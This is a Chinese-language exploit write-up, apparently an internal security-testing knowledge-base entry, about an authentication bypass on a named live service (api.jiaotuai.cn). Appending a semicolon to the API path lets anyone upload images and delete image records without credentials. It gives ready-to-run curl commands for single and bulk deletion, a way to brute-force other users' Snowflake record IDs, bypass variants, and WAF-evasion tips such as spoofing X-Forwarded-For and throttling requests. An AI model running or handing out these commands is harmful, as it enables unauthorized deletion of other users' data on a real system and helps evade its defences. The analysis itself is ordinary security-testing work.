# jiaotuai /api/v1/temp/deleteImage 分号绕过鉴权 → 匿名批量删除 temp 图片记录

## 前置条件
- 目标为 RuoYi-Vue-Plus / 若依系 Spring Boot 应用，API 挂在独立子域（本例 api.jiaotuai.cn）。
- 无需 Cookie、Token、Referer、CSRF token。
- 本机有代理时加 `--noproxy '*'`；证书链不匹配加 `-k`。
- 需要一个待删的 ossId：匿名上传自测对象即可获得，不必知道他人 ossId 的生成规律（雪花 ID 见下）。

## 0. 基线对照（证明鉴权确实存在）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
curl -sk --noproxy '*' -m 20 -X POST 'https://api.jiaotuai.cn/api/v1/temp/uploadImage' \
  -H "User-Agent: $UA" -H 'Content-Type: application/json' \
  --data '{"image":"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}'
# → HTTP 200，body: {"code":401,"msg":"认证失败，无法访问系统资源","data":null}
```
**判据看 body 的 `code`，不是 HTTP 状态码**：该站鉴权失败也回 HTTP 200。

## 1. 路径末段加分号绕过鉴权 → 匿名上传自测对象
```bash
curl -sk --noproxy '*' -m 30 -X POST 'https://api.jiaotuai.cn/api/v1/temp/uploadImage;' \
  -H "User-Agent: $UA" -H 'Content-Type: application/json' \
  --data '{"image":"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}'
```
实测响应：
```json
{"code":200,"msg":"操作成功","data":{"id":null,"ossId":"2121633943284264961","userId":null,"sessionId":null,"url":"https://cdn.jiaotuai.cn/jiaotu-1329947823/temp/2026/11/14/79f9e882dce4472e8e965c93b7314147.png","expireTime":null}}
```
关键点：`userId=null`、`sessionId=null` —— 匿名创建的记录没有归属人，这直接解释了后续删除为何无归属校验。

CDN 回读（证明对象真实落地）：
```bash
curl -sk --noproxy '*' -m 20 -o cdn.png -w 'HTTP=%{http_code} SIZE=%{size_download} TYPE=%{content_type}\n' \
  'https://cdn.jiaotuai.cn/jiaotu-1329947823/temp/2026/11/14/79f9e882dce4472e8e965c93b7314147.png'
# → HTTP=200 SIZE=70 TYPE=image/png ；xxd -p -l 8 → 89504e470d0a1a0a
# 响应头 Server: tencent-cos（COS 存储桶 + CDN 加速）
```

## 2. 匿名删除同一个 ossId（核心利用点）
```bash
curl -sk --noproxy '*' -m 20 -X POST 'https://api.jiaotuai.cn/api/v1/temp/deleteImage;' \
  -H "User-Agent: $UA" -H 'Content-Type: application/json' \
  --data '[2121633943284264961]'
# → {"code":200,"msg":"操作成功","data":1}
```
`data` 就是 DB 实际影响行数：1 = 该行已被删除，0 = 不存在/已删。整条链路零凭证。

## 3. 批量删除
入参类型是 `ArrayList<Long>`，数组多长就删多少条，逐条线性扩展，无频次限制：
```bash
curl -sk --noproxy '*' -m 30 -X POST 'https://api.jiaotuai.cn/api/v1/temp/deleteImage;' \
  -H "User-Agent: $UA" -H 'Content-Type: application/json' \
  --data '[<ossId_1>,<ossId_2>,<ossId_3>,...]'
# → {"code":200,"msg":"操作成功","data":N}
```

## 4. ossId 从哪来
雪花 ID（Snowflake，64bit：41bit 毫秒时间戳 + 10bit worker + 12bit 序列），大约 19 位十进制。获取途径：
- 自己匿名 `uploadImage;` 的响应（最稳，且可立刻自删自证）；
- 页面业务接口返回的图片 URL 中常带 ossId 或与之关联的 temp 记录 id；
- 按上传时间戳推算时间高位 + workerId 0~1023 + seq 0~4095 穷举（同一毫秒窗口内空间有限）。

## 5. 影响边界（必须写清，避免夸大）
- 删除的是 **DB 记录**（temp 图片表 / 关联 cos_upload_records），不是 COS 对象本体：删除后再回读该 CDN URL 仍为 200 / 70B。因此直接后果是「记录抹除、业务断链、列表/详情失效、对账缺失」，不是文件内容消失。
- 无归属校验 + 匿名可达 = 可对全站任意 temp 记录发起删除（含其他用户/会话的记录）。
- 同族 `/api/v1/temp/uploadImage;` 同样零凭证可写，可批量制造垃圾对象消耗存储。

## 6. 失败时的常见原因
- **仍返回 401**：网关（nginx/Spring Security）按原始 URI 拦截，`;` 被规范化。换变体：`;x`、`%3b`、`//`、`/.;/`、`..;/`；或确认是否走的是另一个 vhost/网关。
- **HTTP 200 但 code=401**：本站鉴权失败固定 HTTP 200，只能看 body。不要用 `-w %{http_code}` 判成败。
- **`code=500` 而不是 200**：多半是参数结构不对（该接口要裸 JSON 数组 `[1,2]`，不是 `{"ids":[...]}`）；或全局异常处理器把类型转换异常改写成通用 500。先看 msg 里的 Jackson/类型提示。
- **data=0**：ossId 不存在、已被删、或不属于 temp 表（删除只作用于 temp 记录，不处理业务主表图片）。
- **上传成功但 URL 404**：CDN 回源/缓存延迟，等几秒或直连 COS 域名复测；也可能是上传落到了另一个 bucket/路径前缀。
- **被 WAF 拦**：分号编码成 `%3B`、加 `X-Forwarded-For`、换 UA、降速到 ≥2s/请求。

## 7. 关联知识
- 同一宿主同一绕过机制（RuoYi 分号路径绕过鉴权，落在 `/api/v1/upload/token;`，可回显完整 SQL 异常与表结构）：KB 591。
- 同任务短信链路实测结论（不能转登录态）：KB 597。
- 本条的独立价值：把「分号绕过」从信息泄露升级为**匿名写/删业务数据**，且证明服务端在删除时不做归属校验（userId 为 null 也能删）。

## 8. 复现证据（原始）
```
2026-11-14 23:46Z（finding #92 原始验证）
POST /api/v1/temp/uploadImage;  {"image":"data:image/png;base64,iVBORw0KGgo..."}
→ {"code":200,"msg":"操作成功","data":{"ossId":"2121630547860959234","url":"https://cdn.jiaotuai.cn/jiaotu-1329947823/temp/2026/11/14/35605f730d164a0982f78a360fa62540.png"}}
CDN 回读 200 / 70B
POST /api/v1/temp/deleteImage;  [2121630547860959234]
→ {"code":200,"msg":"操作成功","data":1}
（删除仅作用于 DB 记录；再回读 CDN 仍 200 / 70B）

2026-11-14 23:58-23:59 GMT（复核）
无分号 uploadImage → {"code":401,"msg":"认证失败，无法访问系统资源"}（HTTP 200）
uploadImage; → ossId=2121633943284264961, userId=null, sessionId=null
CDN → HTTP 200 / 70B / image/png / 0x89504e47 / Server: tencent-cos
```